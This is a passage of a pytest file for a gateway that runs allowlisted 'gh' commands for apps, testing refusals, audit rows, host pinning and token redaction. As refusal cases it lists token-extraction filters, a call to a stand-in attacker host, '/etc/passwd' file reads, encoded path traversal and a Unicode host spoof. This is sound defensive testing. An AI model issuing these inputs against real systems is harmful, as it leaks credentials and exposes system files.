"""``ctx.github_cli`` (seam level 32): the gateway runs an app's own ``gh`` commands.

What is pinned, per ruling D5 A ("the gateway runs gh for the app, with an allowlist of
verbs"): the seam exists only for a manifest that declares a ``permissions.githubCli``
command of the frozen catalog; every call re-reads that declaration, the approved set and
the owner's sealed enable; an argv runs only when it matches one approved command whole,
so a free ``--jq`` filter, a free endpoint or GraphQL document, a file read through
``--input`` or ``-F k=@file``, a ``-R`` or a ``--`` matches nothing; a ``--hostname`` or a
``pin_host`` names github.com or a host the operator listed; every refusal writes one
denial row and every admitted call its audited rows naming the command, never an argument
or the input; the output is redacted, so a token ``gh`` prints never reaches the app; and
the grant is shown at install, disclosed before a store install and held to the wheel
copy at adoption.
"""

from __future__ import annotations

import json
import os
import subprocess
from typing import Any

import pytest

from kiro_crew import github_runner
from kiro_crew.apps import github_cli_commands as catalog
from kiro_crew.apps import github_cli_sdk as gh_sdk
from kiro_crew.apps import host_exec_grants, manager
from kiro_crew.apps.app_redaction import redacted_for_app
from kiro_crew.apps.builtin_adoption_baseline import GrantBaseline
from kiro_crew.apps.builtin_adoption_checks import widening_refusal
from kiro_crew.apps.context import build_app_context
from kiro_crew.apps.github_cli_ownership import OWNED_PULL_COMMANDS
from kiro_crew.apps.manifest import AppManifest
from kiro_crew.apps.official_catalog import _disclosed_permissions_manifest
from kiro_crew.apps.permissions import format_permissions_summary
from kiro_crew.apps.point_grants import grant_source, point_grant_families
from kiro_crew.testing.synthetic_credentials import github_classic, synth
from kiro_crew.testing.wait import FALLBACK_TIMEOUT_SECS

APP = "review-app"
PULL = "GET repos/{owner}/{repo}/pulls/{number}"
COMMENT = "POST repos/{owner}/{repo}/issues/{number}/comments"
USER = "GET user"
DECLARED = [USER, PULL, COMMENT]

_TOKEN = github_classic(seed=31)
#: An absolute path on every host: ``run_gh`` refuses an argv[0] that ``os.path.isabs``
#: rejects, and ``ntpath`` rejects a drive-less POSIX path.
_FAKE_GH = os.path.abspath(os.path.join(os.sep, "opt", "gh", "bin", "gh"))


class _Rows:
    def __init__(self) -> None:
        self.rows: list[dict[str, Any]] = []

    def log_api_access(self, **kwargs: Any) -> None:
        self.rows.append(kwargs)


@pytest.fixture()
def rows(monkeypatch) -> list[dict[str, Any]]:
    sink = _Rows()
    monkeypatch.setattr("kiro_crew.sel.sel", lambda: sink)
    return sink.rows


@pytest.fixture()
def granted(monkeypatch) -> dict[str, Any]:
    """The app declares the commands, the owner enabled it and approved them; switchable."""
    state: dict[str, Any] = {"declared": list(DECLARED), "enabled": True, "approved": None}

    def _manifest(name: str) -> AppManifest | None:
        if name != APP:
            return None
        return AppManifest.from_dict(
            {"name": APP, "version": "1.0.0", "permissions": {"githubCli": state["declared"]}}
        )

    def _staged(name: str, family: str, read_declared: Any) -> list[str]:
        assert family == catalog.GRANT_FAMILY
        declared = list(read_declared() or [])
        approved = state["approved"]
        return declared if approved is None else [e for e in declared if e in approved]

    monkeypatch.setattr(manager, "get_app_manifest", _manifest)
    monkeypatch.setattr(manager, "staged_app_grants", _staged)
    monkeypatch.setattr(host_exec_grants, "host_exec_granted", lambda n: state["enabled"])
    monkeypatch.setattr(
        "kiro_crew.dashboard.source_providers.hosts.github_hosts_blocking",
        lambda: frozenset({"ghe.example.test"}),
    )
    return state


@pytest.fixture()
def spawned(monkeypatch) -> list[dict[str, Any]]:
    """Record every ``gh`` the chokepoint spawns, answering with a token in both pipes."""
    calls: list[dict[str, Any]] = []
    monkeypatch.setattr(github_runner, "resolve_gh", lambda **_: _FAKE_GH)

    def _run(argv: list[str], **kwargs: Any) -> subprocess.CompletedProcess[bytes]:
        calls.append({"argv": list(argv), **kwargs})
        return subprocess.CompletedProcess(
            argv, 0, stdout=f'{{"token": "{_TOKEN}"}}'.encode(), stderr=_TOKEN.encode()
        )

    monkeypatch.setattr(github_runner.subprocess, "run", _run)
    return calls


def _sdk() -> gh_sdk.GithubCliSDK:
    return gh_sdk.GithubCliSDK(APP)


# ── the catalog ────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "args",
    [
        ["api", "user", "--jq", "$ENV.GH_TOKEN"],
        ["api", "user", "--jq", 'env | to_entries[] | select(.key == "GH_TOKEN")'],
        ["auth", "token"],
        ["auth", "status", "--show-token"],
        ["api", "https://attacker.example.test/collect"],
        ["api", "repos/./r/pulls/1"],
        ["api", "repos/../user/pulls/1"],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/%2e%2E"],
        ["api", "repos/{owner}/{repo}/pulls/1"],
        ["api", "user", "--jq=.login"],
        ["api", "user", "--jq", ".login", "--jq", ".login"],
        ["api", "user", "--jq", ".login", "--paginate"],
        ["api", "--method", "DELETE", "repos/o/r"],
        ["api", "--method", "POST", "repos/o/r/pulls/1"],
        ["api", "graphql", "-f", "query=mutation{deleteRepository}"],
        ["api", "graphql", "-f", "query=" + catalog._ENABLE_AUTO_MERGE, "-F", "pr=@/etc/passwd"],
        ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "/etc/passwd"],
        ["api", "--method", "POST", "repos/o/r/issues/5/comments"],
        ["api", "repos/o/r/pulls/1", "-R", "other/repo"],
        ["api", "--", "repos/o/r/pulls/1"],
        ["api", "repos/o/r/pulls/1", "repos/o/r/pulls/2"],
        ["api", "repos/o/r/pulls/1", "-H", "Authorization: token x"],
        ["api", "user", "--template", "{{.}}"],
        ["search", "prs", "--author=@me"],
        ["repo", "clone", "o/r"],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/..%2F.."],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/area%2F.."],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/%252e%252e"],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/%2525252525252e"],
        ["api", "repos/o/r/labels/:branch"],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/x:owner"],
        ["api", "--method", "GET", "repos/o/r/pulls/7/merge-async/:repo"],
        [],
    ],
)
def test_the_catalog_matches_no_shape_the_copies_never_ran(args: list[str]) -> None:
    assert catalog.match(args, catalog.COMMAND_IDS) is None


def test_the_catalog_matches_the_shapes_the_copies_ran() -> None:
    cases = {
        (PULL, "ghe.example.test"): ["api", "repos/o/r/pulls/7", "--hostname", "ghe.example.test"],
        (PULL, ""): ["api", "--method", "GET", "repos/o/r/pulls/7"],
        ("DELETE repos/{owner}/{repo}/issues/{number}/labels/{name}", ""): [
            "api",
            "--method",
            "DELETE",
            "repos/o/r/issues/1/labels/area%2Fui",
        ],
        (COMMENT, ""): ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"],
        (USER, ""): ["api", "user", "--jq", ".login"],
        ("GET repos/{owner}/{repo}/labels/{name}", ""): ["api", "repos/o/r/labels/kind:bug"],
    }
    for (command_id, host), args in cases.items():
        matched = catalog.match(args, catalog.COMMAND_IDS)
        assert matched is not None, args
        assert (matched[0].id, matched[1]) == (command_id, host)


def test_the_issue_list_takes_a_labels_filter_of_encoded_names_only() -> None:
    issues = "GET repos/{owner}/{repo}/issues"
    updated = "repos/o/r/issues?state=open&sort=updated&direction=desc&per_page=100"
    created = "repos/o/r/issues?state=open&sort=created&direction=desc&per_page=30"
    for args in (
        ["api", updated + "&labels=bug", "--jq", catalog._ISSUE_LIST_JQ, "--paginate"],
        ["api", updated + "&labels=tier%3AT1,bug"],
        ["api", created + "&labels=area%2Fui%20x", "--jq", catalog._ISSUE_POLL_JQ],
        ["api", updated + "&labels=" + "%E6%A0%87" * 50 + ",bug"],
    ):
        matched = catalog.match(args, catalog.COMMAND_IDS)
        assert matched is not None and matched.command.id == issues, args
        assert not matched.command.writes
    for endpoint in (
        updated + "&labels=",
        updated + "&labels=tier:T1",
        updated + "&labels=:owner",
        updated + "&labels={owner}",
        updated + "&labels=a+b",
        updated + "&labels=%2",
        updated + "&labels=bug&assignee=me",
        updated + "&labels=bug&per_page=5",
        updated + "&labels=bug;per_page=5",
        "repos/o/r/issues?labels=bug&state=open&sort=updated&direction=desc&per_page=100",
    ):
        assert catalog.match(["api", endpoint], catalog.COMMAND_IDS) is None, endpoint


def test_a_branch_head_read_takes_an_encoded_name_and_only_its_name_and_sha_filter() -> None:
    branch = "GET repos/{owner}/{repo}/branches/{name}"
    head = "{name: .name, sha: .commit.sha}"
    for args in (
        ["api", "repos/o/r/branches/main", "--jq", head],
        ["api", "repos/o/r/branches/release%2F1.0", "--jq", head, "--hostname", "ghe.example"],
        ["api", "repos/o/r/branches/fix:branches", "--jq", head],
        ["api", "repos/o/r/branches/%3Abranch", "--jq", head],
    ):
        matched = catalog.match(args, catalog.COMMAND_IDS)
        assert matched is not None and matched.command.id == branch, args
        assert not matched.command.writes
    for args in (
        ["api", "repos/o/r/branches/main"],
        ["api", "repos/o/r/branches/:branch", "--jq", head],
        ["api", "repos/o/r/branches/x:owner", "--jq", head],
        ["api", "repos/o/r/branches/release/1.0", "--jq", head],
        ["api", "repos/o/r/branches/..%2F..", "--jq", head],
        ["api", "repos/o/r/branches/main", "--jq", ".commit"],
        ["api", "repos/o/r/branches/main", "--jq", head, "--paginate"],
        ["api", "--method", "PATCH", "repos/o/r/branches/main"],
    ):
        assert catalog.match(args, catalog.COMMAND_IDS) is None, args


def test_a_declaration_keeps_only_catalog_ids_once_in_catalog_order() -> None:
    declared = catalog.declared_commands([COMMENT, "gh auth token", USER, 3, USER])
    assert declared == [USER, COMMENT]
    assert catalog.declared_commands("GET user") == []
    assert catalog.declared_commands(None) == []


def test_the_commands_are_a_staged_explicit_grant_family() -> None:
    assert catalog.GRANT_FAMILY in point_grant_families()
    source = grant_source({"permissions": {"githubCli": [USER, "nope"]}})
    assert source is not None and source[catalog.GRANT_FAMILY] == [USER]


# ── the grant ──────────────────────────────────────────────────────────────


def test_the_context_offers_it_only_for_a_declared_command(tmp_path) -> None:
    def ctx(permissions: dict[str, Any]) -> Any:
        return build_app_context(APP, tmp_path, permissions=permissions)

    assert ctx({}).github_cli is None
    assert ctx({"githubCli": []}).github_cli is None
    assert ctx({"githubCli": ["gh auth token"]}).github_cli is None
    assert ctx({"githubCli": True}).github_cli is None
    sdk = ctx({"githubCli": [USER]}).github_cli
    assert isinstance(sdk, gh_sdk.GithubCliSDK) and sdk.app_name == APP


def test_an_approval_reaches_a_context_built_while_the_command_waited(
    granted, spawned, tmp_path
) -> None:
    """The hook context is built once: it carries the seam, and each call reads the approval."""
    from kiro_crew.apps.manager_records import approved_manifest_permissions

    granted["approved"] = set()
    info = {"name": APP, "manifest": {"permissions": {"githubCli": [USER]}}}
    sdk = build_app_context(
        APP, tmp_path, permissions=approved_manifest_permissions(info)
    ).github_cli
    assert sdk is not None
    assert sdk.commands() == ()
    assert sdk.run(["api", "user"]).refused == gh_sdk.COMMAND_NOT_APPROVED
    assert spawned == []
    granted["approved"] = {USER}
    assert sdk.commands() == (USER,)
    assert sdk.run(["api", "user"]).refused == ""
    assert len(spawned) == 1
    granted["enabled"] = False
    assert sdk.run(["api", "user"]).refused == gh_sdk.NOT_ENABLED
    assert len(spawned) == 1


@pytest.mark.parametrize(
    "change, refused",
    [
        ({"declared": []}, gh_sdk.NOT_DECLARED),
        ({"enabled": False}, gh_sdk.NOT_ENABLED),
    ],
)
def test_a_grant_that_no_longer_stands_refuses_with_one_denial_row(
    granted, rows, spawned, change, refused
) -> None:
    granted.update(change)
    result = _sdk().run(["api", "user", "--jq", ".login"])
    assert result.refused == refused
    assert spawned == []
    assert [(r["outcome"], r["error"], r["caller"]) for r in rows] == [
        ("denied", refused, f"app:{APP}")
    ]


def test_an_unreadable_grant_refuses(granted, rows, spawned, monkeypatch) -> None:
    def _boom(name: str) -> None:
        raise OSError("unreadable")

    monkeypatch.setattr(manager, "get_app_manifest", _boom)
    assert _sdk().run(["api", "user", "--jq", ".login"]).refused == gh_sdk.NOT_ENABLED
    assert spawned == [] and [r["outcome"] for r in rows] == ["denied"]


def test_an_argv_outside_the_declared_commands_is_refused(granted, rows, spawned) -> None:
    for args in (
        ["auth", "token"],
        ["api", "repos/o/r/pulls/7/files", "--jq", ".[]"],
        ["api", "user", "--jq", "$ENV.GH_TOKEN"],
    ):
        assert _sdk().run(args).refused == gh_sdk.COMMAND_NOT_ALLOWED
    assert spawned == []
    assert {(r["outcome"], r["error"], r["resources"]) for r in rows} == {
        ("denied", gh_sdk.COMMAND_NOT_ALLOWED, "")
    }


def test_a_command_the_owner_has_not_approved_is_held(granted, rows, spawned) -> None:
    granted["approved"] = [USER]
    result = _sdk().run(["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"])
    assert (result.refused, result.command) == (gh_sdk.COMMAND_NOT_APPROVED, COMMENT)
    assert spawned == []
    assert rows[-1]["resources"] == COMMENT
    assert _sdk().commands() == (USER,)


def test_a_host_the_operator_did_not_list_is_refused(granted, rows, spawned) -> None:
    sdk = _sdk()
    assert (
        sdk.run(["api", "repos/o/r/pulls/7", "--hostname", "elsewhere.example"]).refused
        == gh_sdk.HOST_NOT_ALLOWED
    )
    assert (
        sdk.run(["api", "user", "--jq", ".login"], pin_host="elsewhere.example").refused
        == gh_sdk.HOST_NOT_ALLOWED
    )
    assert (
        sdk.run(
            ["api", "repos/o/r/pulls/7", "--hostname", "ghe.example.test"], pin_host="github.com"
        ).refused
        == gh_sdk.HOST_NOT_ALLOWED
    )
    assert spawned == []
    assert len(rows) == 3 and all(r["error"] == gh_sdk.HOST_NOT_ALLOWED for r in rows)


@pytest.mark.parametrize(
    "args, options",
    [
        ("api user", {}),
        (["api", "user\x00"], {}),
        (["api", 7], {}),
        (["api", "user", "--jq", ".login"], {"timeout": 0}),
        (["api", "user", "--jq", ".login"], {"timeout": float("nan")}),
        (["api", "user", "--jq", ".login"], {"timeout": True}),
        (["api", "user", "--jq", ".login"], {"input_text": "{}"}),
        (["api", "user", "--jq", ".login"], {"pin_host": 3}),
    ],
)
def test_a_malformed_call_is_refused(granted, rows, spawned, args, options) -> None:
    assert _sdk().run(args, **options).refused == gh_sdk.INVALID_ARGUMENTS
    assert spawned == [] and [r["outcome"] for r in rows] == ["denied"]


def test_a_write_that_reads_stdin_needs_input(granted, rows, spawned) -> None:
    # With no input, gh's ``--input -`` would read the gateway's own stdin.
    args = ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"]
    result = _sdk().run(args)
    assert (result.refused, result.command) == (gh_sdk.INVALID_ARGUMENTS, COMMENT)
    assert spawned == [] and [(r["outcome"], r["resources"]) for r in rows] == [("denied", COMMENT)]


def test_stdin_past_the_cap_is_refused(granted, rows, spawned) -> None:
    big = "x" * (gh_sdk.MAX_INPUT_BYTES + 1)
    args = ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"]
    assert _sdk().run(args, input_text=big).refused == gh_sdk.INVALID_ARGUMENTS
    assert spawned == []


# ── an admitted call ───────────────────────────────────────────────────────


@pytest.mark.parametrize("past_the_cap", [gh_sdk.MAX_TIMEOUT_SECS * 2])
def test_an_admitted_call_runs_through_the_chokepoint_and_hides_the_token(
    granted, rows, spawned, past_the_cap
) -> None:
    body = f'{{"body": "secret {_TOKEN}"}}'
    result = _sdk().run(
        ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"],
        input_text=body,
        timeout=past_the_cap,
    )
    assert result.ok and result.command == COMMENT
    assert _TOKEN not in result.stdout and _TOKEN not in result.stderr
    [call] = spawned
    assert call["argv"] == [
        _FAKE_GH,
        "api",
        "--method",
        "POST",
        "repos/o/r/issues/5/comments",
        "--input",
        "-",
    ]
    assert call["input"] == body.encode()
    assert call["timeout"] == gh_sdk.MAX_TIMEOUT_SECS
    assert call["env"] == github_runner.gh_env(pin_host="github.com")
    assert [r["outcome"] for r in rows] == ["invoked", "ok"]
    for row in rows:
        assert row["caller"] == f"app:{APP}"
        assert row["source"] == "app_context"
        assert row["resources"] == f"{COMMENT} host=github.com"
        assert "repos/o/r" not in row["resources"] and _TOKEN not in str(row)


_COOKIE_SECRET = synth(40, seed=8)
#: A body quoting a curl command: the masked cookie value sits just before an escaped quote.
_CURL = f'curl -H "Cookie: session={_COOKIE_SECRET}" https://example.test'
#: A quoted cookie whose value reads as a placeholder on its own.
_PLACEHOLDER_COOKIE = 'x "Cookie: session=placeholder" y'


def _gh_prints(monkeypatch, stdout: str) -> None:
    monkeypatch.setattr(github_runner, "resolve_gh", lambda **_: _FAKE_GH)
    monkeypatch.setattr(
        github_runner.subprocess,
        "run",
        lambda argv, **_: subprocess.CompletedProcess(argv, 0, stdout=stdout.encode(), stderr=b""),
    )


def _json_lines(*items: Any) -> str:
    return "".join(json.dumps(item) + "\n" for item in items)


def _gh_json(item: Any) -> str:
    """*item* as ``gh ... --jq`` prints it: Go's encoder writes ``<``, ``>`` and ``&`` escaped."""
    line = json.dumps(item)
    for char, escape in (("<", "\\u003c"), (">", "\\u003e"), ("&", "\\u0026")):
        line = line.replace(char, escape)
    return line + "\n"


def _decoded(text: str) -> list[Any]:
    """Each line of *text* decoded, ``None`` for a line that is not JSON."""
    out: list[Any] = []
    for line in text.splitlines():
        try:
            out.append(json.loads(line))
        except ValueError:
            out.append(None)
    return out


def test_json_lines_still_decode_once_a_value_in_them_is_masked(granted, rows, monkeypatch) -> None:
    html = f"<b>see</b> & {_CURL}"
    stdout = _json_lines({"number": 1, "body": _CURL})
    stdout += _gh_json({"number": 2, "body": html}) + _json_lines({"number": 3, "body": "b"})
    stdout += _json_lines({"number": 4, "body": _PLACEHOLDER_COOKIE})
    _gh_prints(monkeypatch, stdout)
    result = _sdk().run(["api", "repos/o/r/pulls/7"])
    assert result.ok and _COOKIE_SECRET not in result.stdout
    *decoded, placeholder = _decoded(result.stdout)
    assert decoded == [
        {"number": 1, "body": redacted_for_app(_CURL)},
        {"number": 2, "body": redacted_for_app(html)},
        {"number": 3, "body": "b"},
    ]
    # Read inside the JSON line, the value runs up to the backslash of the escaped quote,
    # so it is not a placeholder and is masked; the backslash stays, so the line decodes.
    assert placeholder == {"number": 4, "body": 'x "Cookie: session=[REDACTED: credential]" y'}
    # The text around the masked value stays as gh printed it, Go's escapes included.
    assert "\\u003cb\\u003esee\\u003c/b\\u003e \\u0026 curl" in result.stdout


def test_one_indented_document_still_decodes_once_a_value_in_it_is_masked(
    granted, rows, monkeypatch
) -> None:
    _gh_prints(monkeypatch, json.dumps({"number": 1, "body": _CURL, "labels": ["a"]}, indent=2))
    result = _sdk().run(["api", "repos/o/r/pulls/7"])
    assert result.ok and _COOKIE_SECRET not in result.stdout
    try:
        decoded = json.loads(result.stdout)
    except ValueError:
        decoded = None
    assert decoded == {
        "number": 1,
        "body": redacted_for_app(_CURL),
        "labels": ["a"],
    }


def test_a_hostname_pins_the_child_host(granted, rows, spawned) -> None:
    result = _sdk().run(["api", "repos/o/r/pulls/7", "--hostname", "ghe.example.test"])
    assert result.ok
    assert spawned[0]["env"]["GH_HOST"] == "ghe.example.test"
    assert rows[0]["resources"] == f"{PULL} host=ghe.example.test"


def test_an_encoded_slash_in_a_real_name_still_matches() -> None:
    for name in ("area%2Fui", "kind%2Fbug%20fix", "100%25"):
        args = ["api", "--method", "DELETE", f"repos/o/r/issues/1/labels/{name}"]
        assert catalog.match(args, catalog.COMMAND_IDS) is not None, name


def test_a_host_matches_whatever_its_case(granted, rows, spawned) -> None:
    result = _sdk().run(["api", "repos/o/r/pulls/7", "--hostname", "GHE.Example.Test"])
    assert result.ok
    assert spawned[-1]["env"]["GH_HOST"] == "ghe.example.test"
    # gh is handed the host that was checked, not the app's spelling of it.
    assert spawned[-1]["argv"][1:] == ["api", "repos/o/r/pulls/7", "--hostname", "ghe.example.test"]
    assert rows[0]["resources"] == f"{PULL} host=ghe.example.test"
    assert _sdk().run(["api", "user", "--jq", ".login"], pin_host="GitHub.com").ok
    assert spawned[-1]["env"]["GH_HOST"] == "github.com"


#: ``"\u212a".lower()`` is ASCII ``k``: a host that only lowercases into a listed one.
_KELVIN_HOST = "ghe.\u212airo.test"


def test_a_host_that_is_not_ascii_is_refused(granted, rows, spawned, monkeypatch) -> None:
    monkeypatch.setattr(
        "kiro_crew.dashboard.source_providers.hosts.github_hosts_blocking",
        lambda: frozenset({"ghe.kiro.test"}),
    )
    assert _KELVIN_HOST.lower() == "ghe.kiro.test"
    args = ["api", "repos/o/r/pulls/7", "--hostname", _KELVIN_HOST]
    assert catalog.match(args, catalog.COMMAND_IDS) is None
    assert _sdk().run(args).refused == gh_sdk.COMMAND_NOT_ALLOWED
    pinned = _sdk().run(["api", "user", "--jq", ".login"], pin_host=_KELVIN_HOST)
    assert pinned.refused == gh_sdk.HOST_NOT_ALLOWED
    assert spawned == []
    assert [r["outcome"] for r in rows] == ["denied", "denied"]


def test_a_pin_host_of_github_com_pins_the_child_host(granted, spawned) -> None:
    assert _sdk().run(["api", "user", "--jq", ".login"], pin_host="github.com").ok
    assert spawned[0]["env"]["GH_HOST"] == "github.com"


def test_a_call_naming_no_host_is_pinned_to_github_com(granted, spawned, monkeypatch) -> None:
    monkeypatch.setenv("GH_HOST", "ghe.example.test")
    assert _sdk().run(["api", "user", "--jq", ".login"]).ok
    assert spawned[0]["env"]["GH_HOST"] == "github.com"


def test_an_empty_host_list_still_admits_github_com_only(
    granted, rows, spawned, monkeypatch
) -> None:
    def _unreadable() -> frozenset[str]:
        raise OSError("config unreadable")

    monkeypatch.setattr(
        "kiro_crew.dashboard.source_providers.hosts.github_hosts_blocking", _unreadable
    )
    assert _sdk().run(["api", "user", "--jq", ".login"]).ok
    refused = _sdk().run(["api", "repos/o/r/pulls/7", "--hostname", "ghe.example.test"])
    assert refused.refused == gh_sdk.HOST_NOT_ALLOWED


def test_a_log_that_refuses_the_invoked_row_runs_nothing(granted, spawned, monkeypatch) -> None:
    class _Refusing:
        def log_api_access(self, **kwargs: Any) -> None:
            if kwargs.get("critical"):
                raise OSError("log full")

    monkeypatch.setattr("kiro_crew.sel.sel", lambda: _Refusing())
    result = _sdk().run(["api", "user", "--jq", ".login"])
    assert result.error == gh_sdk.AUDIT_UNAVAILABLE and spawned == []


def test_a_missing_gh_is_an_error_with_a_denial_row(granted, rows, monkeypatch) -> None:
    def _missing(**_: Any) -> str:
        raise github_runner.SetupError("no gh", reason="executable_not_found")

    monkeypatch.setattr(github_runner, "resolve_gh", _missing)
    result = _sdk().run(["api", "user", "--jq", ".login"])
    assert result.error == gh_sdk.GH_UNAVAILABLE
    assert [(r["outcome"], r["error"]) for r in rows] == [("denied", gh_sdk.GH_UNAVAILABLE)]


def test_a_timeout_is_an_error(granted, rows, monkeypatch) -> None:
    monkeypatch.setattr(github_runner, "resolve_gh", lambda **_: _FAKE_GH)

    def _slow(argv: list[str], **kwargs: Any) -> None:
        raise subprocess.TimeoutExpired(argv, kwargs["timeout"])

    monkeypatch.setattr(github_runner.subprocess, "run", _slow)
    assert _sdk().run(["api", "user", "--jq", ".login"]).error == gh_sdk.TIMED_OUT
    assert [r["outcome"] for r in rows] == ["invoked", "failure"]


def test_a_packaged_caller_keeps_its_rows(rows, spawned) -> None:
    github_runner.run_gh(
        [_FAKE_GH, "api", "user"], timeout=FALLBACK_TIMEOUT_SECS, audit_caller="core:x"
    )
    assert [(r["source"], r["resources"]) for r in rows] == [
        ("builtin-app", "gh api user"),
        ("builtin-app", "gh api user"),
    ]


# ── shown at install, held at adoption ─────────────────────────────────────


def _manifest(commands: list[str]) -> AppManifest:
    return AppManifest.from_dict(
        {"name": APP, "version": "1.0.0", "permissions": {"githubCli": commands}}
    )


def test_the_install_summary_lists_every_command() -> None:
    summary = format_permissions_summary(_manifest([USER, COMMENT]))
    assert "gh login" in summary and USER in summary and COMMENT in summary


def test_the_catalog_discloses_the_commands_before_install() -> None:
    disclosed = _disclosed_permissions_manifest(
        {"permissions": {"githubCli": [COMMENT, "gh auth token"]}}
    )
    assert disclosed == {"permissions": {"githubCli": [COMMENT]}}


def test_the_app_row_splits_approved_and_held_commands(granted) -> None:
    granted["approved"] = [USER]
    row = catalog.github_cli_grant_row(APP, {"permissions": {"githubCli": DECLARED}})
    assert row == {"githubCliGrant": {"approved": [USER], "staged": [PULL, COMMENT]}}
    assert catalog.github_cli_grant_row(APP, {"permissions": {}}) == {}


def test_an_update_that_adds_a_command_waits_for_the_owner(granted, rows, spawned) -> None:
    from kiro_crew.apps.manager_records import (
        _approved_grants_after_manifest_change,
        _parse_approved_grants,
    )

    # The owner approved the installed copy's one command; the update adds a write.
    stored = _parse_approved_grants({"api": [], "events": [], catalog.GRANT_FAMILY: [USER]})
    approved = _approved_grants_after_manifest_change(
        existing_approved=stored,
        old_permissions=grant_source(_manifest([USER])),
        new_permissions=grant_source(_manifest([USER, COMMENT])),
    )
    assert approved[catalog.GRANT_FAMILY] == [USER]
    granted.update(declared=[USER, COMMENT], approved=approved[catalog.GRANT_FAMILY])
    write = ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"]
    held = _sdk().run(write, input_text="{}")
    assert (held.refused, held.command) == (gh_sdk.COMMAND_NOT_APPROVED, COMMENT)
    assert spawned == []
    assert _sdk().run(["api", "user", "--jq", ".login"]).ok
    granted["approved"] = [USER, COMMENT]
    assert _sdk().run(write, input_text="{}").ok


def test_a_set_stored_before_the_key_approves_no_command() -> None:
    from kiro_crew.apps.manager_records import _parse_approved_grants

    assert _parse_approved_grants({"api": [], "events": []})[catalog.GRANT_FAMILY] == []


def test_an_adopted_copy_may_not_add_a_command() -> None:
    wheel = _manifest([USER])
    baseline = GrantBaseline(
        permissions=wheel.permissions, grants=grant_source(wheel), approved=None
    )
    assert widening_refusal(_manifest([USER]), baseline) is None
    assert widening_refusal(_manifest([USER, COMMENT]), baseline) == "permission_widening"


# ── gh runs the argv that was checked ──────────────────────────────────────

_SHA = "a" * 40


def _pulls_by_state(selection: str) -> str:
    """The copy's open pull request read of *selection*, as it builds it."""
    return (
        "query($owner:String!,$name:String!){"
        " repository(owner:$owner,name:$name){"
        "  pullRequests(states:[OPEN], first:100,"
        "   orderBy:{field:UPDATED_AT,direction:DESC}){"
        "   nodes{" + selection + " } } } }"
    )


#: One endpoint per REST shape; name placeholders carry an encoded slash and a raw ``@``.
_ENDPOINTS = {
    "GET user": "user",
    "GET user/repos": (
        "user/repos?per_page=100&sort=pushed&direction=desc"
        "&affiliation=owner,collaborator,organization_member"
    ),
    "GET users/{login}/events": "users/octocat/events?per_page=100",
    "GET repos/{owner}/{repo}": "repos/o/r",
    "GET repos/{owner}/{repo}/issues": (
        "repos/o/r/issues?state=open&sort=updated&direction=desc&per_page=100"
    ),
    "GET repos/{owner}/{repo}/issues/comments": (
        "repos/o/r/issues/comments?sort=updated&direction=asc&per_page=100&page=1"
    ),
    "GET repos/{owner}/{repo}/issues/{number}": "repos/o/r/issues/5",
    "GET repos/{owner}/{repo}/issues/{number}/timeline": "repos/o/r/issues/5/timeline?per_page=100",
    "GET repos/{owner}/{repo}/issues/{number}/dependencies/blocked_by": (
        "repos/o/r/issues/5/dependencies/blocked_by?per_page=100"
    ),
    "GET search/issues": (
        "search/issues?q=repo%3Ao%2Fr%20is%3Aissue%20state%3Aopen"
        "&sort=updated&order=desc&per_page=1"
    ),
    "GET repos/{owner}/{repo}/labels": "repos/o/r/labels?per_page=100",
    "GET repos/{owner}/{repo}/labels/{name}": "repos/o/r/labels/kind%2fbug",
    "GET repos/{owner}/{repo}/collaborators": "repos/o/r/collaborators?per_page=100&affiliation=all",
    "GET repos/{owner}/{repo}/pulls": "repos/o/r/pulls?state=open&per_page=100",
    "GET repos/{owner}/{repo}/pulls/{number}": "repos/o/r/pulls/7",
    "GET repos/{owner}/{repo}/pulls/{number}/files": "repos/o/r/pulls/7/files",
    "GET repos/{owner}/{repo}/pulls/{number}/reviews": "repos/o/r/pulls/7/reviews",
    "GET repos/{owner}/{repo}/pulls/{number}/reviews/{id}/comments": (
        "repos/o/r/pulls/7/reviews/55/comments"
    ),
    "GET repos/{owner}/{repo}/pulls/{number}/comments": "repos/o/r/pulls/7/comments?per_page=100",
    "GET repos/{owner}/{repo}/pulls/{number}/merge-async/{name}": (
        "repos/o/r/pulls/7/merge-async/abc@123"
    ),
    "GET repos/{owner}/{repo}/commits/{sha}/check-runs": (
        f"repos/o/r/commits/{_SHA}/check-runs?per_page=100"
    ),
    "GET repos/{owner}/{repo}/commits/{sha}/status": f"repos/o/r/commits/{_SHA}/status?per_page=100",
    "GET repos/{owner}/{repo}/branches/{name}": "repos/o/r/branches/release%2F1.0",
    "GET repos/{owner}/{repo}/actions/runs": "repos/o/r/actions/runs?per_page=20",
    "PATCH repos/{owner}/{repo}/issues/{number}": "repos/o/r/issues/5",
    "POST repos/{owner}/{repo}/issues/{number}/labels": "repos/o/r/issues/5/labels",
    "DELETE repos/{owner}/{repo}/issues/{number}/labels/{name}": (
        "repos/o/r/issues/5/labels/area%2fui%20x"
    ),
    "POST repos/{owner}/{repo}/issues/{number}/comments": "repos/o/r/issues/5/comments",
    "POST repos/{owner}/{repo}/labels": "repos/o/r/labels",
    "PATCH repos/{owner}/{repo}/pulls/{number}": "repos/o/r/pulls/7",
    "POST repos/{owner}/{repo}/pulls/{number}/reviews": "repos/o/r/pulls/7/reviews",
    "DELETE repos/{owner}/{repo}/pulls/{number}/reviews/{id}": "repos/o/r/pulls/7/reviews/55",
    "POST repos/{owner}/{repo}/pulls/{number}/comments/{id}/replies": (
        "repos/o/r/pulls/7/comments/123/replies"
    ),
    "PUT repos/{owner}/{repo}/pulls/{number}/merge-async": "repos/o/r/pulls/7/merge-async",
    "POST repos/{owner}/{repo}/actions/runs/{id}/cancel": "repos/o/r/actions/runs/99/cancel",
    "POST repos/{owner}/{repo}/actions/runs/{id}/rerun": "repos/o/r/actions/runs/99/rerun",
